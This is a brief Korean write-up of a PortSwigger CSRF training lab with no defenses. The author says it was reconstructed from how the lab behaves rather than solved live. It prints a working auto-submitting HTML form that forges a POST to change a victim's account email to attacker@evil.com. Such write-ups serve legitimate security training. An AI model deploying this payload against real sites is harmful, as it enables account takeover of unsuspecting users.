# 방어가 전혀 없는 CSRF 취약점

- 원문: [Lab](https://portswigger.net/web-security/csrf/lab-no-defenses)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

방어가 없는 이메일 변경 요청을 CSRF로 위조.

## 풀이

```
<form action="https://VICTIM/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit()</script>
```

## 포인트

- CSRF 토큰이 없으면 자동 제출 폼만으로 성립.
